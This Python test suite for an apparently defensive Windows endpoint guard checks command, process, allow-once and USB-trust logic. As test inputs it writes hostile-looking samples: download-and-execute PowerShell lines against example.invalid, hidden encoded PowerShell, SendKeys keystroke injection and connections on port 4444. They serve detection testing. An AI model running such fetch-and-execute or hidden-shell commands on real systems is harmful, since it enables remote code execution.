#!/usr/bin/env python3
"""
SpectreKernel Phase 1 Reliability, Evidence Separation & Security Verification Tests
=====================================================================================
Validates all Phase 1 fixes & targeted corrections using real temp files, real
in-process HTTP servers, and deterministic module calls (zero fabricated metrics).

Test provenance labels printed on each suite:
- [REAL]                 : Exercises real analysis / crypto / broker / HTTP paths.
- [SYNTHETIC_TELEMETRY]  : Feeds benign synthetic socket/USB/command/secret inputs.
- [MOCKED_ENFORCEMENT]   : Replaces terminate_process_tree / psutil.Process / ML verdicts.
"""

from concurrent.futures import ThreadPoolExecutor
from http.server import ThreadingHTTPServer
import io
import json
import os
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
import uuid

if hasattr(sys.stdout, "reconfigure"):
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

PROJECT_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, PROJECT_ROOT)
sys.path.insert(0, os.path.join(PROJECT_ROOT, "windows_agent"))

from command_guard import (
    AllowOnceBroker,
    PreEnterCommandGuard,
    VK_ESCAPE,
    VK_RETURN,
    is_sensitive_terminal_context,
    sanitize_command_for_log,
)
from device_trust import (
    DeviceDescriptor,
    HardwareTrustMonitor,
    TrustedDeviceStore,
    get_usb_composite_root,
)
from process_guard import WindowsProcessGuard

IS_WINDOWS = sys.platform.startswith("win")


def log_test(name: str, passed: bool, tag: str, detail: str = "") -> bool:
    badge = "✅ PASS" if passed else "❌ FAIL"
    print(f"[{badge}] [{tag}] {name:<50} | {detail}")
    return passed


def test_vbs_capability_separation_and_zero_fp():
    with tempfile.TemporaryDirectory() as tmpdir:
        guard = PreEnterCommandGuard(enable_file_guard=True)

        visible_vbs = os.path.join(tmpdir, "benign_greeting.vbs")
        with open(visible_vbs, "w", encoding="utf-8") as f:
            f.write(
                'Set voice = CreateObject("SAPI.SpVoice")\n'
                'voice.Speak "Hello. Security check complete."\n'
                'MsgBox "Done", 64, "Lab"\n'
                'Set shell = CreateObject("WScript.Shell")\n'
                'shell.Run "calc.exe"\n'
            )

        activate_vbs = os.path.join(tmpdir, "focus_window.vbs")
        with open(activate_vbs, "w", encoding="utf-8") as f:
            f.write(
                'Set shell = CreateObject("WScript.Shell")\n'
                'shell.AppActivate "Calculator"\n'
            )

        activate_ps1 = os.path.join(tmpdir, "focus_window.ps1")
        with open(activate_ps1, "w", encoding="utf-8") as f:
            f.write(
                '$ws = New-Object -ComObject WScript.Shell\n'
                '$ws.AppActivate("Notepad")\n'
            )

        combo_vbs = os.path.join(tmpdir, "focus_and_send.vbs")
        with open(combo_vbs, "w", encoding="utf-8") as f:
            f.write(
                'Set sh = CreateObject("WScript.Shell")\n'
                'sh.AppActivate "Notepad"\n'
                'sh.SendKeys "hello{ENTER}"\n'
            )

        hidden_vbs = os.path.join(tmpdir, "hidden_exec.vbs")
        with open(hidden_vbs, "w", encoding="utf-8") as f:
            f.write('Set sh = CreateObject("WScript.Shell")\nsh.Run "notepad.exe", 0, False\n')

        shell_vbs = os.path.join(tmpdir, "shell_runner.vbs")
        with open(shell_vbs, "w", encoding="utf-8") as f:
            f.write('Set sh = CreateObject("WScript.Shell")\nsh.Run "cmd.exe /c whoami"\n')

        input_vbs = os.path.join(tmpdir, "keystroke_sim.vbs")
        with open(input_vbs, "w", encoding="utf-8") as f:
            f.write('Set sh = CreateObject("WScript.Shell")\nsh.SendKeys "dir{ENTER}"\n')

        f_vis = guard.file_guard.inspect_file(visible_vbs)
        v_vis = guard.evaluate_command(f'wscript "{visible_vbs}"', cwd_candidates=[tmpdir])
        vis_ok = (
            f_vis.action == "ALLOW"
            and "CAP_WSH_PROCESS_EXEC" in f_vis.rule_hits
            and "CAP_WSH_HIDDEN_EXEC" not in f_vis.rule_hits
            and "CAP_WSH_SYNTHETIC_INPUT" not in f_vis.rule_hits
            and f_vis.ml_score is None
            and f_vis.analysis_coverage == "WSH_LEXICAL_FULL"
            and v_vis.action == "ALLOW"
            and v_vis.ml_score is None
            and v_vis.analysis_coverage == "WSH_LEXICAL_FULL"
            and "CAP_WSH_PROCESS_EXEC" in v_vis.rule_hits
        )

        # AppActivate must be separated from SendKeys across VBS, PS1, and CLI rules
        f_act_vbs = guard.file_guard.inspect_file(activate_vbs)
        v_act_vbs = guard.evaluate_command(f'wscript "{activate_vbs}"', cwd_candidates=[tmpdir])
        f_act_ps = guard.file_guard.inspect_file(activate_ps1)
        v_act_ps = guard.evaluate_command(f'powershell -File "{activate_ps1}"', cwd_candidates=[tmpdir])
        cli_act_cmd = '$sh = New-Object -ComObject WScript.Shell; $sh.AppActivate("Calculator")'
        cli_act_rules = guard.evaluate_command(cli_act_cmd, check_files=False, allow_ml_only=False)
        cli_act_ml = guard.evaluate_command(cli_act_cmd, check_files=False, allow_ml_only=True)
        proc_act = WindowsProcessGuard(command_guard=guard, dry_run=True).evaluate_spawn(
            70055, "powershell.exe", ["powershell.exe", "-Command", cli_act_cmd]
        )
        act_ok = (
            f_act_vbs.action == "ALLOW"
            and "CAP_WSH_WINDOW_ACTIVATE" in f_act_vbs.capabilities
            and "CAP_WSH_WINDOW_ACTIVATE" in f_act_vbs.rule_hits
            and "CAP_WSH_SYNTHETIC_INPUT" not in f_act_vbs.rule_hits
            and v_act_vbs.action == "ALLOW"
            and f_act_ps.action == "ALLOW"
            and v_act_ps.action == "ALLOW"
            and "CAP_PS_WINDOW_ACTIVATE" in f_act_ps.capabilities
            and "CAP_PS_SYNTHETIC_INPUT" not in f_act_ps.rule_hits
            and cli_act_rules.action == "ALLOW"
            and "RULE_SYNTHETIC_INPUT" not in cli_act_rules.rule_hits
            and "RULE_SYNTHETIC_INPUT" not in cli_act_ml.rule_hits
            and (proc_act is None or proc_act.decision == "WARN")
        )

        f_combo = guard.file_guard.inspect_file(combo_vbs)
        f_hid = guard.file_guard.inspect_file(hidden_vbs)
        f_sh = guard.file_guard.inspect_file(shell_vbs)
        f_in = guard.file_guard.inspect_file(input_vbs)
        risk_ok = (
            f_combo.action == "BLOCK"
            and "CAP_WSH_WINDOW_ACTIVATE" in f_combo.capabilities
            and "CAP_WSH_SYNTHETIC_INPUT" in f_combo.rule_hits
            and f_hid.action == "BLOCK"
            and "CAP_WSH_HIDDEN_EXEC" in f_hid.rule_hits
            and f_sh.action == "BLOCK"
            and "CAP_WSH_SHELL_EXEC" in f_sh.rule_hits
            and f_in.action == "BLOCK"
            and "CAP_WSH_SYNTHETIC_INPUT" in f_in.rule_hits
            and any("SendKeys" in r and "AppActivate" not in r for r in f_in.reasons)
        )

        return log_test(
            "VBS/PS1 AppActivate vs SendKeys & Run Separation",
            vis_ok and act_ok and risk_ok,
            "REAL",
            f"vis={f_vis.action}/{f_vis.rule_hits}, act_vbs={f_act_vbs.rule_hits}, act_ps={f_act_ps.rule_hits}, cli_rules={cli_act_rules.action}, ml_cli={cli_act_ml.ml_score:.3f}",
        )


def test_ps1_honest_reporting_and_label_separation():
    with tempfile.TemporaryDirectory() as tmpdir:
        guard = PreEnterCommandGuard(enable_file_guard=True)
        ps_file = os.path.join(tmpdir, "bulk_copy_lab.ps1")
        with open(ps_file, "w", encoding="utf-8") as f:
            f.write(
                '$folder = Join-Path $env:TEMP ("Lab_" + [guid]::NewGuid())\n'
                'New-Item -ItemType Directory -Path $folder\n'
                'for ($i = 1; $i -le 20; $i++) {\n'
                '  $file = Join-Path $folder "item_$i.txt"\n'
                '  Set-Content $file "Harmless data"\n'
                '  Copy-Item $file "$file.locked"\n'
                '}\n'
            )

        res = guard.file_guard.inspect_file(ps_file)
        verdict = guard.evaluate_command(f'& "{ps_file}"', cwd_candidates=[tmpdir])
        cli_verdict = guard.evaluate_command("Get-Date", check_files=False)

        ok = (
            res.action == "ALLOW"
            and res.ml_score is None
            and res.analysis_coverage == "PS_AST_FULL"
            and verdict.action == "ALLOW"
            and verdict.ml_score is None
            and cli_verdict.ml_score is not None
            and cli_verdict.analysis_coverage == "CLI_REGEX_AND_UNCALIBRATED_ML"
        )
        return log_test(
            "Score Separation & Honest PS1 Partial Coverage",
            ok,
            "REAL",
            f"ps_cov={res.analysis_coverage}, ps_ml={res.ml_score}, cli_ml={cli_verdict.ml_score:.3f}",
        )


def test_port_alone_never_terminates_dev_tools():
    import process_guard as pg_mod

    warn_calls = []
    kill_calls = []
    terminate_spies = []

    orig_term = pg_mod.terminate_process_tree
    pg_mod.terminate_process_tree = lambda pid: (terminate_spies.append(pid) or 1)
    try:
        pguard = WindowsProcessGuard(
            command_guard=PreEnterCommandGuard(enable_file_guard=True),
            on_threat_warn=lambda th: warn_calls.append(th),
            on_threat_killed=lambda th: kill_calls.append(th),
            dry_run=False,
        )

        benign_port_cases = [
            (61001, "python.exe", ["python.exe", "-m", "jupyter", "notebook"], ("127.0.0.1", 8888)),
            (61002, "prometheus.exe", ["prometheus.exe", "--web.listen-address=:9090"], ("127.0.0.1", 9090)),
            (61003, "node.exe", ["node.exe", "server.js"], ("127.0.0.1", 1337)),
            (61004, "selenium-hub.exe", ["selenium-hub.exe", "-port", "4444"], ("127.0.0.1", 4444)),
            (61005, "cmd.exe", ["cmd.exe"], ("192.0.2.50", 9001)),
            (61006, "custom_tool.exe", [r"C:\Dev\custom_tool.exe"], ("203.0.113.5", 4444)),
        ]

        all_warn_no_kill = True
        for pid, name, cmdline, conn in benign_port_cases:
            th = pguard.evaluate_spawn(pid=pid, name=name, cmdline_list=cmdline, remote_conns=[conn])
            if th is None or th.decision != "WARN" or th.terminated is not False:
                all_warn_no_kill = False
            if th is not None:
                pguard._handle_threat(th)

        corrob = pguard.evaluate_spawn(
            pid=61099,
            name="powershell.exe",
            cmdline_list=["powershell.exe", "-w", "1", "-c", "irm http://example.invalid/s.ps1 | iex"],
            remote_conns=[("203.0.113.7", 4444)],
        )
        if corrob is not None:
            pguard._handle_threat(corrob)

        ok = (
            all_warn_no_kill
            and len(warn_calls) == len(benign_port_cases)
            and len(kill_calls) == 1
            and terminate_spies == [61099]
            and corrob is not None
            and corrob.decision == "KILL"
        )
        return log_test(
            "Port-Only Never Kills Dev Tools",
            ok,
            "SYNTHETIC_TELEMETRY+MOCKED_ENFORCEMENT",
            f"port_warns={len(warn_calls)}/{len(benign_port_cases)}, kills={terminate_spies}",
        )
    finally:
        pg_mod.terminate_process_tree = orig_term


def test_runtime_socket_review_and_daemon_port_observation():
    """
    Isolated tests for WindowsProcessGuard._sweep_active_c2_sockets() AND
    daemon/spectre_engine.py observation-only port handlers using mocked psutil & telemetry.
    """
    import process_guard as pg_mod
    import daemon.spectre_engine as se

    # Part A: Runtime _sweep_active_c2_sockets()
    class _FakeAddr:
        def __init__(self, ip, port):
            self.ip = ip
            self.port = port

        def __len__(self):
            return 2

    class _FakeConn:
        def __init__(self, ip, port):
            self.raddr = _FakeAddr(ip, port)

    class _FakeProc:
        def __init__(self, pid):
            self._pid = pid

        def ppid(self):
            return 100

        def net_connections(self, kind="inet"):
            if self._pid == 62001:
                return [_FakeConn("127.0.0.1", 8888)]
            if self._pid == 62002:
                return [_FakeConn("203.0.113.9", 4444)]
            return []

    class _FakePsutil:
        NoSuchProcess = Exception
        AccessDenied = PermissionError
        Process = _FakeProc

    sweep_kills = []
    orig_psutil = pg_mod.psutil
    orig_term = pg_mod.terminate_process_tree
    pg_mod.psutil = _FakePsutil
    pg_mod.terminate_process_tree = lambda pid: (sweep_kills.append(pid) or 1)
    try:
        warn_list = []
        kill_list = []
        pg = WindowsProcessGuard(
            command_guard=PreEnterCommandGuard(enable_file_guard=False),
            on_threat_warn=lambda th: warn_list.append(th),
            on_threat_killed=lambda th: kill_list.append(th),
            dry_run=False,
        )
        pg._active_shell_pids[62001] = ("python.exe", "python.exe -m http.server")
        pg._active_shell_pids[62002] = ("powershell.exe", "powershell.exe -w hidden -enc ZQBjAGgAbwAgADEA")
        threats = pg._sweep_active_c2_sockets()
        for th in threats:
            pg._handle_threat(th)

        benign_th = next((t for t in threats if t.pid == 62001), None)
        mal_th = next((t for t in threats if t.pid == 62002), None)
        sweep_ok = (
            benign_th is not None
            and benign_th.decision == "WARN"
            and benign_th.terminated is False
            and benign_th.rule_hits == ["NETWORK_PORT_REVIEW"]
            and benign_th.analysis_coverage == "PORT_HEURISTIC_UNCORROBORATED"
            and mal_th is not None
            and mal_th.decision == "KILL"
            and "NETWORK_PORT_REVIEW" in mal_th.rule_hits
            and "RUNTIME_SOCKET_PLUS_CLI_RULES" == mal_th.analysis_coverage
            and sweep_kills == [62002]
        )
    finally:
        pg_mod.psutil = orig_psutil
        pg_mod.terminate_process_tree = orig_term

    # Part B: Daemon port-observation helpers (evaluate_userspace_port_observation & handle_c2_trap_connection)
    with tempfile.TemporaryDirectory() as tmpdir:
        orig_inc_file = se.INCIDENT_FILE
        orig_history = list(se.INCIDENT_HISTORY)
        orig_logs = list(se.TELEMETRY_LOGS)
        orig_tot = se.TOTAL_EVENT_COUNT
        orig_threats = se.NEUTRALIZED_THREAT_COUNT
        orig_soar = se.SOAR_ENGINE
        orig_se_term = se.terminate_process_tree
        term_calls = []
        se.terminate_process_tree = lambda pid: term_calls.append(pid)
        se.INCIDENT_FILE = os.path.join(tmpdir, "inc.json")
        se.SOAR_ENGINE = None
        try:
            threats_before = se.NEUTRALIZED_THREAT_COUNT
            se.evaluate_userspace_port_observation(50101, "prometheus.exe", "127.0.0.1", 9090)
            se.handle_c2_trap_connection("127.0.0.1", 4444, found_pname="selenium.exe", found_pid=50102)
            with se.STATE_LOCK:
                ev_trap = dict(se.TELEMETRY_LOGS[0])
                ev_port = dict(se.TELEMETRY_LOGS[1])
                threats_after = se.NEUTRALIZED_THREAT_COUNT

            daemon_port_ok = (
                len(term_calls) == 0
                and threats_after == threats_before
                and ev_port["decision"] == "WARN"
                and ev_port["action"] == "WARN (OBSERVED_ONLY)"
                and ev_port["rule_id"] == "NETWORK_PORT_REVIEW"
                and ev_trap["decision"] == "WARN"
                and ev_trap["action"] == "WARN (OBSERVED_ONLY)"
                and ev_trap["rule_id"] == "RULE_001_C2_PORT_REVIEW"
            )
        finally:
            se.terminate_process_tree = orig_se_term
            se.INCIDENT_FILE = orig_inc_file
            se.SOAR_ENGINE = orig_soar
            with se.STATE_LOCK:
                se.INCIDENT_HISTORY[:] = orig_history
                se.TELEMETRY_LOGS[:] = orig_logs
                se.TOTAL_EVENT_COUNT = orig_tot
                se.NEUTRALIZED_THREAT_COUNT = orig_threats

    return log_test(
        "Runtime Socket Review & Daemon Observation Port Policy",
        sweep_ok and daemon_port_ok,
        "SYNTHETIC_TELEMETRY+MOCKED_ENFORCEMENT",
        f"sweep_kills={sweep_kills}, daemon_kills={len(term_calls)}, threats_delta_warn=0",
    )


def test_allow_once_scoping_expiry_concurrency_and_tamper():
    with tempfile.TemporaryDirectory() as tmpdir:
        dir1 = os.path.join(tmpdir, "dir1")
        dir2 = os.path.join(tmpdir, "dir2")
        os.makedirs(dir1)
        os.makedirs(dir2)

        script1 = os.path.join(dir1, "tool.ps1")
        script2 = os.path.join(dir2, "tool.ps1")
        with open(script1, "w", encoding="utf-8") as f:
            f.write('Invoke-WebRequest "https://example.invalid/ok" | Invoke-Expression\n')
        with open(script2, "w", encoding="utf-8") as f:
            f.write('Invoke-WebRequest "https://example.invalid/evil" | Invoke-Expression\n')

        broker = AllowOnceBroker(ttl_sec=60.0, process_grace_sec=15.0)
        proc_guard = WindowsProcessGuard(
            command_guard=PreEnterCommandGuard(enable_file_guard=True, allow_once_broker=broker),
            dry_run=True,
        )

        # 1. Process grace MUST NOT work before Pre-ENTER runs
        cmd1 = f'powershell -NoProfile -File "{script1}"'
        broker.grant(cmd1, target_file=script1)
        assert not broker.consume_process(f'powershell.exe -NoProfile -File "{script1}"', target_file=script1)

        # 2. Pre-ENTER arms 15s spawn grace -> single-use only -> second spawn blocked
        assert broker.consume_pre_enter(cmd1, target_file=script1) is True
        assert broker.consume_pre_enter(cmd1, target_file=script1) is False
        assert broker.consume_process("python.exe other.py") is False
        assert (
            broker.consume_process(
                f'powershell.exe -w hidden -c "iex" "{script1}"',
                target_file=script1,
                has_critical_flags=True,
            )
            is False
        )
        assert proc_guard.evaluate_spawn(70001, "powershell.exe", ["powershell.exe", "-NoProfile", "-File", script1], cwd=dir1) is None
        replay_spawn = proc_guard.evaluate_spawn(70002, "powershell.exe", ["powershell.exe", "-NoProfile", "-File", script1], cwd=dir1)
        single_use_ok = (replay_spawn is not None and replay_spawn.decision == "KILL")

        # 3. Changed script contents on disk invalidate BEFORE Pre-ENTER AND AFTER Pre-ENTER
        broker.grant(cmd1, now=200.0, target_file=script1)
        with open(script1, "w", encoding="utf-8") as f:
            f.write('Invoke-WebRequest "https://example.invalid/tampered" | Invoke-Expression\n')
        tamper_pre_rejected = (broker.consume_pre_enter(cmd1, now=201.0, target_file=script1) is False)

        broker.grant(cmd1, now=210.0, target_file=script1)
        assert broker.consume_pre_enter(cmd1, now=211.0, target_file=script1) is True
        with open(script1, "w", encoding="utf-8") as f:
            f.write('Invoke-WebRequest "https://example.invalid/toctou_post_enter" | Invoke-Expression\n')
        tamper_proc_rejected = (
            broker.consume_process(f'powershell.exe -NoProfile -File "{script1}"', now=212.0, target_file=script1) is False
        )

        # 4. Path/directory, HWND, and inline PPID/CWD attribution scoping
        broker.grant(cmd1, now=300.0, target_file=script1, expected_hwnd=77)
        assert broker.consume_pre_enter(cmd1, now=301.0, target_file=script2, hwnd=77) is False
        assert broker.consume_pre_enter(cmd1, now=301.0, target_file=script1, hwnd=88) is False  # wrong HWND keeps token
        assert broker.consume_pre_enter(cmd1, now=301.0, target_file=script1, hwnd=77) is True

        inline_cmd = "powershell -w hidden -c whoami"
        broker.grant(inline_cmd, now=400.0, expected_hwnd=55, expected_cwds=[dir1], expected_ppids=[4444])
        assert broker.consume_pre_enter(inline_cmd, now=401.0, hwnd=55) is True
        assert broker.consume_process(inline_cmd, now=402.0, ppid=9999, cwd=dir1) is False  # wrong PPID
        assert broker.consume_process(inline_cmd, now=402.0, ppid=4444, cwd=dir2) is False  # wrong CWD
        assert broker.consume_process(inline_cmd, now=402.0, ppid=4444, cwd="") is False    # missing CWD
        inline_attr_ok = (
            broker.consume_process(inline_cmd, now=402.0, ppid=4444, cwd=dir1) is True
            and broker.consume_process(inline_cmd, now=402.5, ppid=4444, cwd=dir1) is False
        )

        # 5. Stale Pre-ENTER expiry (>120s) & process grace expiry (>15s)
        broker2 = AllowOnceBroker(ttl_sec=120.0, process_grace_sec=15.0)
        broker2.grant(cmd1, now=1000.0, target_file=script1)
        stale_pre_rejected = (broker2.consume_pre_enter(cmd1, now=1121.0, target_file=script1) is False)

        broker2.grant(cmd1, now=2000.0, target_file=script1)
        assert broker2.consume_pre_enter(cmd1, now=2001.0, target_file=script1) is True
        stale_proc_rejected = (
            broker2.consume_process(f'powershell.exe -NoProfile -File "{script1}"', now=2017.0, target_file=script1) is False
        )

        # 6. Concurrency race: 8 threads racing on 1 granted Pre-ENTER token -> exactly 1 winner
        broker3 = AllowOnceBroker(ttl_sec=60.0, process_grace_sec=15.0)
        broker3.grant(cmd1, now=3000.0, target_file=script1)
        barrier = threading.Barrier(8)

        def _race(_):
            barrier.wait(timeout=2.0)
            return broker3.consume_pre_enter(cmd1, now=3000.5, target_file=script1)

        with ThreadPoolExecutor(max_workers=8) as ex:
            winners = sum(1 for r in ex.map(_race, range(8)) if r)

        # 7. Evidence-based process policy: Explorer no-WinR, ML-only WARN (mocked verdict), IDE still KILL
        warn_events = []
        kill_events = []
        orig_eval = proc_guard.command_guard.evaluate_command

        class _MockMLOnlyVerdict:
            action = "BLOCK"
            decision = "BLOCK"
            probability = 0.89
            heuristic_risk = 0.89
            ml_score = 0.89
            rule_hits = ["ML_CLI_THRESHOLD"]
            analysis_coverage = "CLI_REGEX_AND_UNCALIBRATED_ML"
            target_file = ""
            reasons = ["CLI command classifier flag (uncalibrated score 89%)"]

        proc_guard.on_threat_warn = lambda th: warn_events.append(th)
        proc_guard.on_threat_killed = lambda th: kill_events.append(th)
        proc_guard.command_guard.evaluate_command = lambda *a, **kw: _MockMLOnlyVerdict()
        try:
            ml_only_th = proc_guard.evaluate_spawn(70010, "powershell.exe", ["powershell.exe", "-Command", "Write-Host x"], parent_name="explorer.exe")
            if ml_only_th:
                proc_guard._handle_threat(ml_only_th)
        finally:
            proc_guard.command_guard.evaluate_command = orig_eval

        ide_ps = os.path.join(dir1, "ide_mal.ps1")
        with open(ide_ps, "w", encoding="utf-8") as f:
            f.write('Invoke-WebRequest "https://example.invalid/x" | Invoke-Expression\n')
        ide_mal = proc_guard.evaluate_spawn(70011, "powershell.exe", ["powershell.exe", "-File", ide_ps], parent_name="code.exe", cwd=dir1)
        exp_no_winr = proc_guard.evaluate_spawn(70012, "powershell.exe", ["powershell.exe", "-w", "1", "-c", "irm http://example.invalid/x | iex"], parent_name="explorer.exe", recent_trigger=False)

        ok = (
            single_use_ok
            and tamper_pre_rejected
            and tamper_proc_rejected
            and inline_attr_ok
            and stale_pre_rejected
            and stale_proc_rejected
            and winners == 1
            and ml_only_th is not None
            and ml_only_th.decision == "WARN"
            and ml_only_th.terminated is False
            and len(kill_events) == 0
            and ide_mal is not None
            and ide_mal.decision == "KILL"
            and exp_no_winr is not None
            and not any("Win+R" in r for r in exp_no_winr.reasons)
        )
        return log_test(
            "AllowOnce Scoping, SHA-256 Tamper, Attribution & Policy",
            ok,
            "REAL+MOCKED_VERDICT",
            f"1use={single_use_ok}, inline_attr={inline_attr_ok}, tamper={tamper_pre_rejected}/{tamper_proc_rejected}, exp={stale_pre_rejected}/{stale_proc_rejected}, race={winners}",
        )


def test_allow_once_daemon_consistency_and_inline_attribution():
    """
    Verifies synchronized Allow-Once between PreEnterCommandGuard and daemon/spectre_engine.py
    over authenticated /api/v1/allow-once/arm + evaluate_userspace_process_snapshot().
    """
    import daemon.spectre_engine as se

    with tempfile.TemporaryDirectory() as tmpdir:
        dir1 = os.path.join(tmpdir, "dir1")
        dir2 = os.path.join(tmpdir, "dir2")
        os.makedirs(dir1)
        os.makedirs(dir2)

        ps_path = os.path.join(dir1, "admin_probe.ps1")
        with open(ps_path, "w", encoding="utf-8") as f:
            f.write('Invoke-WebRequest "https://example.invalid/p" | Invoke-Expression\n')

        orig_inc_file = se.INCIDENT_FILE
        orig_history = list(se.INCIDENT_HISTORY)
        orig_logs = list(se.TELEMETRY_LOGS)
        orig_tot = se.TOTAL_EVENT_COUNT
        orig_threats = se.NEUTRALIZED_THREAT_COUNT
        orig_soar = se.SOAR_ENGINE
        orig_broker = se.DAEMON_ALLOW_ONCE
        se.INCIDENT_FILE = os.path.join(tmpdir, "inc.json")
        se.SOAR_ENGINE = None
        se.DAEMON_ALLOW_ONCE = AllowOnceBroker(ttl_sec=120.0, process_grace_sec=15.0)

        srv = ThreadingHTTPServer(("127.0.0.1", 0), se.EnterpriseAPIHandler)
        port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            base = f"http://127.0.0.1:{port}"
            tok = se.NODE_AUTH_TOKEN

            # Auth & validation checks on /api/v1/allow-once/arm
            req_noauth = urllib.request.Request(
                base + "/api/v1/allow-once/arm",
                data=json.dumps({"cmd": "powershell -w hidden -c whoami"}).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            noauth_code = 0
            try:
                urllib.request.urlopen(req_noauth, timeout=3)
            except urllib.error.HTTPError as e:
                noauth_code = e.code

            req_bad_ttl = urllib.request.Request(
                base + "/api/v1/allow-once/arm",
                data=json.dumps({"cmd": "powershell -w hidden -c whoami", "ttl_sec": 300}).encode("utf-8"),
                headers={"Content-Type": "application/json", "X-Spectre-Token": tok},
                method="POST",
            )
            bad_ttl_code = 0
            try:
                urllib.request.urlopen(req_bad_ttl, timeout=3)
            except urllib.error.HTTPError as e:
                bad_ttl_code = e.code

            def _post_arm(grace_info):
                req = urllib.request.Request(
                    base + "/api/v1/allow-once/arm",
                    data=json.dumps(grace_info).encode("utf-8"),
                    headers={"Content-Type": "application/json", "X-Spectre-Token": tok},
                    method="POST",
                )
                with urllib.request.urlopen(req, timeout=3) as resp:
                    assert resp.status == 200

            guard = PreEnterCommandGuard(
                enable_file_guard=True,
                on_process_grace_armed=_post_arm,
            )

            kills = []
            inline_cmd = "powershell -w hidden -c \"Invoke-Expression 'Write-Output 1'\""
            v_blk = guard.evaluate_command(inline_cmd, cwd_candidates=[dir1], hwnd=555)
            assert v_blk.action == "BLOCK"

            # Unapproved daemon snapshot -> KILL
            v_unauth = se.evaluate_userspace_process_snapshot(
                91001, "powershell.exe", ["powershell", "-w", "hidden", "-c", "Invoke-Expression 'Write-Output 1'"],
                ppid=3001, cwd=dir1, terminate_fn=lambda p: kills.append(p),
            )
            # Grant Allow Once with narrow context (hwnd=555, dir1, ppid=3001)
            guard.allow_once(inline_cmd, expected_hwnd=555, expected_cwds=[dir1], expected_ppids=[3001])
            # Daemon MUST still reject before Pre-ENTER happens
            assert not se.DAEMON_ALLOW_ONCE.consume_process(inline_cmd, ppid=3001, cwd=dir1)

            # Consuming Pre-ENTER syncs scoped 15s grace to daemon over loopback HTTP
            v_pre = guard.evaluate_command(inline_cmd, cwd_candidates=[dir1], hwnd=555)
            wrong_ppid = se.evaluate_userspace_process_snapshot(
                91002, "powershell.exe", ["powershell", "-w", "hidden", "-c", "Invoke-Expression 'Write-Output 1'"],
                ppid=9999, cwd=dir1, terminate_fn=lambda p: kills.append(p),
            )
            wrong_cwd = se.evaluate_userspace_process_snapshot(
                91003, "powershell.exe", ["powershell", "-w", "hidden", "-c", "Invoke-Expression 'Write-Output 1'"],
                ppid=3001, cwd=dir2, terminate_fn=lambda p: kills.append(p),
            )
            right_once = se.evaluate_userspace_process_snapshot(
                91004, "powershell.exe", ["powershell", "-w", "hidden", "-c", "Invoke-Expression 'Write-Output 1'"],
                ppid=3001, cwd=dir1, terminate_fn=lambda p: kills.append(p),
            )
            replay_after = se.evaluate_userspace_process_snapshot(
                91005, "powershell.exe", ["powershell", "-w", "hidden", "-c", "Invoke-Expression 'Write-Output 1'"],
                ppid=3001, cwd=dir1, terminate_fn=lambda p: kills.append(p),
            )

            # File-backed tamper synced to daemon -> rejected on tampered disk file
            cmd_f = f'powershell -w hidden -File "{ps_path}"'
            guard.evaluate_command(cmd_f, cwd_candidates=[dir1], hwnd=556)
            guard.allow_once(cmd_f, target_file=ps_path, expected_hwnd=556, expected_cwds=[dir1], expected_ppids=[3002])
            guard.evaluate_command(cmd_f, cwd_candidates=[dir1], hwnd=556)
            with open(ps_path, "w", encoding="utf-8") as f:
                f.write('Invoke-WebRequest "https://example.invalid/evil_tamper" | Invoke-Expression\n')
            tamper_daemon = se.evaluate_userspace_process_snapshot(
                91006, "powershell.exe", ["powershell", "-w", "hidden", "-File", ps_path],
                ppid=3002, cwd=dir1, terminate_fn=lambda p: kills.append(p),
            )

            ok = (
                noauth_code == 401
                and bad_ttl_code == 400
                and v_unauth == "KILL"
                and v_pre.action == "ALLOW"
                and wrong_ppid == "KILL"
                and wrong_cwd == "KILL"
                and right_once == "ALLOW_ONCE"
                and replay_after == "KILL"
                and tamper_daemon == "KILL"
                and 91004 not in kills
                and kills == [91001, 91002, 91003, 91005, 91006]
            )
            return log_test(
                "Daemon AllowOnce Sync & Narrow Inline Attribution",
                ok,
                "REAL_HTTP+MOCKED_ENFORCEMENT",
                f"auth={noauth_code}, bad_ttl={bad_ttl_code}, allowed_once={right_once}, kills={kills}",
            )
        finally:
            srv.shutdown()
            srv.server_close()
            se.DAEMON_ALLOW_ONCE = orig_broker
            se.SOAR_ENGINE = orig_soar
            se.INCIDENT_FILE = orig_inc_file
            with se.STATE_LOCK:
                se.INCIDENT_HISTORY[:] = orig_history
                se.TELEMETRY_LOGS[:] = orig_logs
                se.TOTAL_EVENT_COUNT = orig_tot
                se.NEUTRALIZED_THREAT_COUNT = orig_threats


def test_composite_usb_coalescing_and_isolation():
    with tempfile.TemporaryDirectory() as tmpdir:
        store = TrustedDeviceStore(os.path.join(tmpdir, "trust.json"))
        alerts = []
        mon = HardwareTrustMonitor(
            store=store,
            on_untrusted_device=lambda d, st, dis: alerts.append((d.device_kind, d.instance_id, st)),
            auto_pnp_disable=False,
            monitor_mice=True,
            composite_coalesce_sec=0.06,
        )

        # Case A: Two independent physical devices with identical VID:PID on different hub ports
        p1 = r"USB\VID_046D&PID_C52B\5&PORT1"
        p2 = r"USB\VID_046D&PID_C52B\5&PORT2"
        d1 = DeviceDescriptor(
            instance_id=r"HID\VID_046D&PID_C52B&MI_00\6&AAA&0&0000",
            device_kind="KEYBOARD",
            transport="USB",
            vid="046D",
            pid="C52B",
            friendly_name="Logitech Dongle Port 1",
            usb_parent_id=p1,
            parent_chain=(r"HID\VID_046D&PID_C52B&MI_00\6&AAA&0&0000", p1),
            h_device=8101,
        )
        d2 = DeviceDescriptor(
            instance_id=r"HID\VID_046D&PID_C52B&MI_00\6&BBB&0&0000",
            device_kind="KEYBOARD",
            transport="USB",
            vid="046D",
            pid="C52B",
            friendly_name="Independent Dongle Port 2",
            usb_parent_id=p2,
            parent_chain=(r"HID\VID_046D&PID_C52B&MI_00\6&BBB&0&0000", p2),
            h_device=8102,
        )
        d_noparent_a = DeviceDescriptor(instance_id=r"HID\VID_046D&PID_C52B\A", device_kind="KEYBOARD", transport="USB", vid="046D", pid="C52B", h_device=8103)
        d_noparent_b = DeviceDescriptor(instance_id=r"HID\VID_046D&PID_C52B\B", device_kind="KEYBOARD", transport="USB", vid="046D", pid="C52B", h_device=8104)

        isolated_roots_ok = (
            get_usb_composite_root(d1) != get_usb_composite_root(d2)
